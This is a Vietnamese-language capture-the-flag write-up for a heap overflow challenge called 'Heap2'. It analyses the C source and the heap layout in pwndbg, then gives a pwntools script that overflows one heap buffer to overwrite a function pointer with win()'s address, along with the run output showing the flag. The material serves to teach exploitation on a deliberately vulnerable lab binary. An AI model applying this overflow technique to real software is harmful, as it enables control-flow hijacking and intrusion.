## Heap2

### Phân tích challenge

Link chall: https://learn.cylabacademy.org/library/435?page=1&category=6&search=heap

Source code:

```chall.c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#define FLAGSIZE_MAX 64

int num_allocs;
char *x;
char *input_data;

void win() {
    // Print flag
    char buf[FLAGSIZE_MAX];
    FILE *fd = fopen("flag.txt", "r");
    fgets(buf, FLAGSIZE_MAX, fd);
    printf("%s\n", buf);
    fflush(stdout);

    exit(0);
}

void check_win() { ((void (*)())*(int*)x)(); }

void print_menu() {
    printf("\n1. Print Heap\n2. Write to buffer\n3. Print x\n4. Print Flag\n5. "
           "Exit\n\nEnter your choice: ");
    fflush(stdout);
}

void init() {

    printf("\nI have a function, I sometimes like to call it, maybe you should change it\n");
    fflush(stdout);

    input_data = malloc(5);
    strncpy(input_data, "pico", 5);
    x = malloc(5);
    strncpy(x, "bico", 5);
}

void write_buffer() {
    printf("Data for buffer: ");
    fflush(stdout);
    scanf("%s", input_data);
}

void print_heap() {
    printf("[*]   Address   ->   Value   \n");
    printf("+-------------+-----------+\n");
    printf("[*]   %p  ->   %s\n", input_data, input_data);
    printf("+-------------+-----------+\n");
    printf("[*]   %p  ->   %s\n", x, x);
    fflush(stdout);
}

int main(void) {

    // Setup
    init();

    int choice;

    while (1) {
        print_menu();
	if (scanf("%d", &choice) != 1) exit(0);

        switch (choice) {
        case 1:
            // print heap
            print_heap();
            break;
        case 2:
            write_buffer();
            break;
        case 3:
            // print x
            printf("\n\nx = %s\n\n", x);
            fflush(stdout);
            break;
        case 4:
            // Check for win condition
            check_win();
            break;
        case 5:
            // exit
            return 0;
        default:
            printf("Invalid choice\n");
            fflush(stdout);
        }
    }
}
```

Nhìn vào pwndbg ta thấy dấu hiệu rất rõ ràng của việc file binary được tối ưu hóa, có khả năng là mức nào đó cao hơn `-O0`, vì nếu chỉ là mức `-O0` thì sẽ không inline được như này. Hàm `init()` được inline luôn vào hàm `main()`.

![image](https://hackmd.io/_uploads/Sy8ZKYJafl.png)

Bên cạnh đó một chi tiết khác của việc tối ưu hóa. Ta có thể thấy trong source code gốc dùng hàm `printf()` trong khi assembly hiển thị sử dụng hàm `puts()`. Điều này hoàn toàn có thể xảy ra ở mức `-O0`, ở mức `-O0` thì mình cho rằng nó chưa thực sự được gọi là tối ưu hóa, but anyway... khi tra cứu thấy vẫn được gọi là Compiler Built-in Optimization nên yeah, sao cũng được.

---

Điểm đầu tiên cần phân tích có lẽ là hàm `init()`

```c
void init() {

    printf("\nI have a function, I sometimes like to call it, maybe you should change it\n");
    fflush(stdout);

    input_data = malloc(5);
    strncpy(input_data, "pico", 5);
    x = malloc(5);
    strncpy(x, "bico", 5);
}
```

Hàm này được gọi đến đầu tiên trong hàm `main()`. Qua 2 lệnh `malloc()` nó cấp phát 2 chunk.

Sau khi cấp phát xong, ta có 2 allocated chunk.

![image](https://hackmd.io/_uploads/HkhPAF1Tfe.png)

Do chưa hề gọi lệnh `free()` nên 2 chunk này chưa bị phân loại vào bins nào.

Tìm 2 chunk được `malloc()` trong `init` thì cũng dễ dàng xác định thôi. Do cả bài này thì chỉ có 2 chỗ gọi `malloc(5)`, mà đã gọi `malloc(5)` thì tối đa chỉ có cấp phát với size là `0x20` chứ không thể nào là các chunk từ `0x100` trở lên được.

Quan sát cụ thể các thành phần của chunk `input_data` qua lệnh `vis`:

```clike
input_data = malloc(5);
strncpy(input_data, "pico", 5);
```

![image](https://hackmd.io/_uploads/BJq1Fq1Tfg.png)

Phần `prev_size` bị có màu giống với phần trước.

Hãy để ý hàm `check_win()`. Nó thực thi lệnh của hàm được trả về trong `x`. Có nghĩa là cái con trỏ mà trỏ đến userdata sẽ được trả về cho `x`. Vậy chỉ cần làm cách nào đó để tận dụng hàm `write_buffer()` để ghi đè từ vùng của `input_data` sang `x` là được

```c
void write_buffer() {
    printf("Data for buffer: ");
    fflush(stdout);
    scanf("%s", input_data);
}
```

Đoạn code của hàm `check_win`:
```c
void check_win() { ((void (*)())*(int*)x)(); }
```

Có thể tách đoạn code này ra thành các phần riêng biệt để dễ theo dõi:

```
(void(*)() | *(int*)x) | ()
           |           |   
Ép giá trị |  Ép kiểu  | Kí hiệu () gọi thực thi hàm
thành dạng |  thành int|     
con trỏ    |  để nhận  |     
hàm        | đúng 4byte|
 
```

Biết nó gọi hàm ở `x`. Vậy ta chỉ cần làm sao ghi đè phần userdata ở `x` sao cho nội dung là con trỏ hàm `win()` là được.

![image](https://hackmd.io/_uploads/Skj0MoJpfg.png)

### Exploit

```exploit.py
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
from pwn import *

exe = context.binary = ELF(args.EXE or './chall')




def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    else:
        return process([exe.path] + argv, *a, **kw)

gdbscript = '''
b *init
b *main
b *main+223
b *main+330
b *check_win
'''.format(**locals())

# -- Exploit goes here --

# io = start()

io = remote('xebec.cylabacademy.net', 41419)


win = 0x4011a0

payload1 = b'2'
io.sendline(payload1)

payload2 = b'aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa'
payload2 += p32(win)
io.sendline(payload2)

payload3 = b'1'
io.sendline(payload3)

payload4 = b'4'
io.sendline(payload4)

io.interactive()
```

```bash
khanh@LAPTOP-4AOS3DM5:~/CTF/picoCTF/heap2$ python exploit.py
[*] '/home/khanh/CTF/picoCTF/heap2/chall'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    Stripped:   No
    Debuginfo:  Yes
[+] Opening connection to xebec.cylabacademy.net on port 41419: Done
[*] Switching to interactive mode

I have a function, I sometimes like to call it, maybe you should change it

1. Print Heap
2. Write to buffer
3. Print x
4. Print Flag
5. Exit

Enter your choice: Data for buffer:
1. Print Heap
2. Write to buffer
3. Print x
4. Print Flag
5. Exit

Enter your choice: [*]   Address   ->   Value
+-------------+-----------+
[*]   0x1fb6d2b0  ->   aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa\xa0\x11@
+-------------+-----------+
[*]   0x1fb6d2d0  ->   \xa0\x11@

1. Print Heap
2. Write to buffer
3. Print x
4. Print Flag
5. Exit

Enter your choice: academy{and_down_the_road_we_go_7029e460}
[*] Got EOF while reading in interactive
$
```


